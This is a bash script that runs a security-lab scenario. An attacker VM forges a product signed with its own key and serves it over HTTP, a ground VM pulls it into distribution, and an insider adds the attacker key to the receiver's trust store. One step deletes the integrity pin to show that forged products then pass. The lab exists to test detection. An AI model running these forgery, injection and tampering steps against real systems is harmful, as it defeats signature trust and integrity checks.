#!/usr/bin/env bash
# S9 orchestration (run from the host, lab up). Config/trust-store tampering by an insider on the
# receiver, and the config-integrity pin that catches it.
#
#   bash run_s9.sh setup          # attacker makes its OWN key; copy tools
#   bash run_s9.sh baseline       # product signed with the attacker key -> REJECTED KEY_UNKNOWN
#   bash run_s9.sh tamper         # insider adds the attacker key to the trust store, restart
#                                 #   -> config pin MISMATCH -> receiver HALTS CONFIG_TAMPERED
#   bash run_s9.sh demo-unpinned  # show the consequence if config were NOT pinned
#   bash run_s9.sh restore        # remove the attacker key, re-pin, restart
set -uo pipefail
LAB="$(cd "$(dirname "${BASH_SOURCE[0]}")/../.." && pwd)"
V="/c/Program Files/Vagrant/bin/vagrant"
IMG="nginx:1.27-alpine"
KEYID="attacker-evil"
TRUST=/etc/eo-receiver/trusted_keys.json
PINS=/etc/eo-receiver/config.sha256
STATE="$LAB/scenarios/s9_config/.state"
cd "$LAB" || exit 1
att () { timeout 120 "$V" ssh eo-attacker --no-tty -c "$1" </dev/null 2>/dev/null | tr -d '\r'; }
gnd () { timeout 120 "$V" ssh eo-ground  --no-tty -c "$1" </dev/null 2>/dev/null | tr -d '\r'; }
rcv () { timeout 120 "$V" ssh eo-receiver --no-tty -c "$1" </dev/null 2>/dev/null | tr -d '\r'; }

do_setup () {
  echo "attacker generates its OWN key + pubkey hex"
  PUB=$(att "python3 - <<'PY'
from cryptography.hazmat.primitives.asymmetric.ed25519 import Ed25519PrivateKey
from cryptography.hazmat.primitives import serialization as s
k=Ed25519PrivateKey.generate()
open('/tmp/attacker_key.pem','wb').write(k.private_bytes(s.Encoding.PEM,s.PrivateFormat.PKCS8,s.NoEncryption()))
print(k.public_key().public_bytes(s.Encoding.Raw,s.PublicFormat.Raw).hex())
PY")
  echo "$PUB" > "$STATE"
  echo "attacker pubkey ${PUB:0:16}..."
  B=$(base64 -w0 scenarios/s2_stolen_key/forge.py); att "echo $B | base64 -d > /tmp/forge.py"
  echo "copying tamper_config.py to receiver"
  C=$(base64 -w0 scenarios/s9_config/tamper_config.py); rcv "echo $C | base64 -d | sudo tee /opt/tamper_config.py >/dev/null && echo ready"
}

forge_inject () {   # forge a product with the ATTACKER key; prints id
  local id
  id=$(att "python3 /tmp/forge.py --key /tmp/attacker_key.pem --key-id $KEYID --upstream http://192.168.56.10:8080 --out /tmp/evil | tail -1")
  [ -z "$id" ] && { echo ""; return 1; }
  att "cd /tmp/evil && setsid nohup python3 -m http.server 8101 >/tmp/s101.log 2>&1 </dev/null & disown; sleep 1" >/dev/null
  gnd "sudo docker run --rm -v eo-ground_dist:/d $IMG sh -c 'cd /d/products && for e in png manifest.json manifest.sig; do wget -q -T 8 -O $id.\$e.part http://192.168.56.66:8101/$id.\$e && mv $id.\$e.part $id.\$e; done'" >/dev/null
  att "pkill -f '8101' 2>/dev/null" >/dev/null
  echo "$id"
}

case "${1:-}" in
  setup) do_setup;;
  baseline)
    echo "=== S9 baseline: product signed with the attacker's own key (expect REJECTED KEY_UNKNOWN)"
    ID=$(forge_inject); echo "injected $ID; waiting ~40s"; sleep 40
    rcv "sudo journalctl -u eo-receiver -o cat --no-pager -n 300 | grep -F '$ID' | tail -1";;
  tamper)
    PUB=$(cat "$STATE" 2>/dev/null)
    echo "=== S9 insider adds the attacker key to the trust store, then restarts"
    rcv "sudo python3 /opt/tamper_config.py $TRUST add $KEYID $PUB && sudo systemctl restart eo-receiver && echo tampered+restarted"
    echo "waiting for integrity check ..."; sleep 20
    rcv "sudo journalctl -u eo-receiver -o cat --no-pager -n 10 | grep -E 'integrity|CONFIG|HALTED' | tail -3"
    echo "(expect integrity FAILED config_pin MISMATCH -> HALTED CONFIG_TAMPERED)";;
  demo-unpinned)
    echo "=== consequence if config were NOT pinned: remove the pin, keep the tampered store, restart"
    rcv "sudo rm -f $PINS && sudo systemctl restart eo-receiver && echo unpinned+restarted"
    echo "waiting ~20s"; sleep 20
    ID=$(forge_inject); echo "injected attacker-key product $ID; waiting ~40s"; sleep 40
    rcv "sudo journalctl -u eo-receiver -o cat --no-pager -n 400 | grep -F '$ID' | tail -2"
    echo "(layer 1 now PASSED - attacker key trusted; reconciliation still raises KEY_COMPROMISE)";;
  restore)
    echo "=== restore: remove attacker key, re-pin config, restart"
    rcv "sudo python3 /opt/tamper_config.py $TRUST remove $KEYID; sudo env PYTHONPATH=/opt/eo-receiver /opt/venv/bin/python -c 'from src.security.model_integrity import pin_config; pin_config(\"/etc/eo-receiver\",\"$PINS\")'; sudo chmod a+rX $PINS 2>/dev/null; sudo systemctl restart eo-receiver && echo restored"
    sleep 15
    rcv "sudo journalctl -u eo-receiver -o cat --no-pager -n 6 | grep -E 'integrity|NOT_DETECTED' | tail -2";;
  cleanup)
    for ID in /tmp/evil; do :; done
    rcv "sudo python3 /opt/tamper_config.py $TRUST remove $KEYID 2>/dev/null; sudo rm -f /opt/tamper_config.py; echo cleaned"
    att "rm -rf /tmp/evil /tmp/attacker_key.pem 2>/dev/null; echo att_cleaned"
    rm -f "$STATE";;
  *) echo "usage: bash run_s9.sh {setup|baseline|tamper|demo-unpinned|restore|cleanup}";;
esac
